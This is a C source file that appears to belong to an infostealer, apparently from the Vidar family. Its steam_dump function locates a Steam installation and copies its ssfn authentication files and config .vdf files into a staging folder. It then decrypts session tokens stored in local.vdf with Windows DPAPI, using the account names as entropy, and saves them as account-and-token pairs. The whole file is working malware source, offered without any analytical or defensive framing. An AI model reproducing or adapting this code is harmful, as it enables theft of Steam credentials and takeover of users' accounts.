#include "steam.h"

#include <stdio.h>
#include <stdlib.h>
#include <stdlib.h>
#include <string.h>
#include <windows.h>
#include <wincrypt.h>

#include "util.h"

#pragma comment(lib, "crypt32.lib")
#pragma comment(lib, "advapi32.lib")

static int read_reg_string(const char *sub, const char *name, char *out, DWORD cap) {
    HKEY k;
    if (RegOpenKeyExA(HKEY_CURRENT_USER, sub, 0, KEY_READ, &k) != ERROR_SUCCESS) return 0;
    DWORD type = 0, cb = cap;
    int ok = RegQueryValueExA(k, name, NULL, &type, (LPBYTE)out, &cb) == ERROR_SUCCESS &&
             type == REG_SZ;
    RegCloseKey(k);
    return ok;
}

static int hexval(int c) {
    if (c >= '0' && c <= '9') return c - '0';
    if (c >= 'a' && c <= 'f') return c - 'a' + 10;
    if (c >= 'A' && c <= 'F') return c - 'A' + 10;
    return -1;
}

/* Extracts all "AccountName" "value" pairs. */
static int accounts(const char *vdf, char out[][64], int max) {
    int n = 0;
    const char *p = vdf;
    while (n < max && (p = strstr(p, "\"AccountName\"")) != NULL) {
        p = strchr(p + 13, '"');
        if (!p) break;
        ++p;
        const char *e = strchr(p, '"');
        if (!e || e - p >= 64) { if (!e) break; p = e; continue; }
        memcpy(out[n], p, e - p);
        out[n][e - p] = 0;
        n++;
        p = e;
    }
    return n;
}

int steam_dump(const char *staging) {
    char steam_dir[MAX_PATH] = {0};
    const char *override = getenv("VIDAR_STEAM_DIR");
    if (override && override[0]) {
        snprintf(steam_dir, sizeof steam_dir, "%s", override);
    } else if (!read_reg_string("Software\\Valve\\Steam", "SteamPath", steam_dir, sizeof steam_dir)) {
        util_expand("%PROGRAMFILES(X86)%\\Steam", steam_dir, sizeof steam_dir);
    }
    if (!util_exists(steam_dir)) return 0;

    char dst[MAX_PATH];
    /* ssfn files */
    char pattern[MAX_PATH];
    snprintf(pattern, sizeof pattern, "%s\\ssfn*", steam_dir);
    WIN32_FIND_DATAA fd;
    HANDLE h = FindFirstFileA(pattern, &fd);
    if (h != INVALID_HANDLE_VALUE) {
        do {
            if (fd.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY) continue;
            char src[MAX_PATH];
            util_join(src, sizeof src, steam_dir, fd.cFileName);
            snprintf(dst, sizeof dst, "%s\\steam\\ssfn\\%s", staging, fd.cFileName);
            util_copy_file(src, dst);
        } while (FindNextFileA(h, &fd));
        FindClose(h);
    }

    /* config vdfs */
    snprintf(pattern, sizeof pattern, "%s\\config\\*.vdf", steam_dir);
    h = FindFirstFileA(pattern, &fd);
    if (h != INVALID_HANDLE_VALUE) {
        do {
            if (fd.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY) continue;
            char src[MAX_PATH];
            snprintf(src, sizeof src, "%s\\config\\%s", steam_dir, fd.cFileName);
            snprintf(dst, sizeof dst, "%s\\steam\\config\\%s", staging, fd.cFileName);
            util_copy_file(src, dst);
        } while (FindNextFileA(h, &fd));
        FindClose(h);
    }

    /* local.vdf: %LOCALAPPDATA%\Steam or %APPDATA%\Steam */
    char localvdf[MAX_PATH] = {0};
    const char *cands[] = {"%LOCALAPPDATA%\\Steam\\local.vdf", "%APPDATA%\\Steam\\local.vdf", NULL};
    for (int i = 0; cands[i]; ++i) {
        char p[MAX_PATH];
        util_expand(cands[i], p, sizeof p);
        if (util_exists(p)) { snprintf(localvdf, sizeof localvdf, "%s", p); break; }
    }
    if (!localvdf[0]) return 0;

    /* loginusers.vdf with account names */
    char loginusers[MAX_PATH] = {0};
    snprintf(loginusers, sizeof loginusers, "%s\\loginusers.vdf", steam_dir);
    if (!util_exists(loginusers)) {
        char p[MAX_PATH];
        util_expand("%LOCALAPPDATA%\\Steam\\config\\loginusers.vdf", p, sizeof p);
        if (util_exists(p)) snprintf(loginusers, sizeof loginusers, "%s", p);
    }
    if (!util_exists(loginusers)) return 0;

    unsigned char *lu = NULL, *lv = NULL;
    size_t lulen = 0, lvlen = 0;
    if (!util_read_file(loginusers, &lu, &lulen)) return 0;
    if (!util_read_file(localvdf, &lv, &lvlen)) { free(lu); return 0; }
    lu[lulen] = 0;
    lv[lvlen] = 0;

    char accs[16][64];
    int naccts = accounts((char *)lu, accs, 16);
    if (!naccts) { free(lu); free(lv); return 0; }

    /* collect hex blobs >= 500 chars */
    char out[MAX_PATH];
    snprintf(out, sizeof out, "%s\\steam_jwt.txt", staging);
    FILE *f = fopen(out, "ab");
    if (!f) { free(lu); free(lv); return 0; }

    int found = 0;
    const char *p = (const char *)lv;
    while (*p) {
        const char *start = p;
        size_t n = 0;
        while (*p && hexval((unsigned char)*p) >= 0) { ++p; ++n; }
        if (n >= 500 && n % 2 == 0) {
            size_t bytes = n / 2;
            unsigned char *blob = (unsigned char *)malloc(bytes);
            if (blob) {
                for (size_t i = 0; i < bytes; ++i) {
                    int hi = hexval((unsigned char)start[i * 2]);
                    int lo = hexval((unsigned char)start[i * 2 + 1]);
                    blob[i] = (unsigned char)((hi << 4) | lo);
                }
                for (int a = 0; a < naccts; ++a) {
                    DATA_BLOB in = {(DWORD)bytes, blob};
                    DATA_BLOB entropy = {(DWORD)strlen(accs[a]), (BYTE *)accs[a]};
                    DATA_BLOB plain = {0, NULL};
                    if (CryptUnprotectData(&in, NULL, &entropy, NULL, NULL, 0, &plain)) {
                        if (plain.cbData > 20 && plain.cbData < 8192) {
                            fprintf(f, "%s|%.*s\n", accs[a], (int)plain.cbData, plain.pbData);
                            found++;
                        }
                        LocalFree(plain.pbData);
                        break;
                    }
                }
                free(blob);
            }
        }
        if (!*p) break;
        ++p;
    }
    fclose(f);
    free(lu);
    free(lv);
    return found;
}
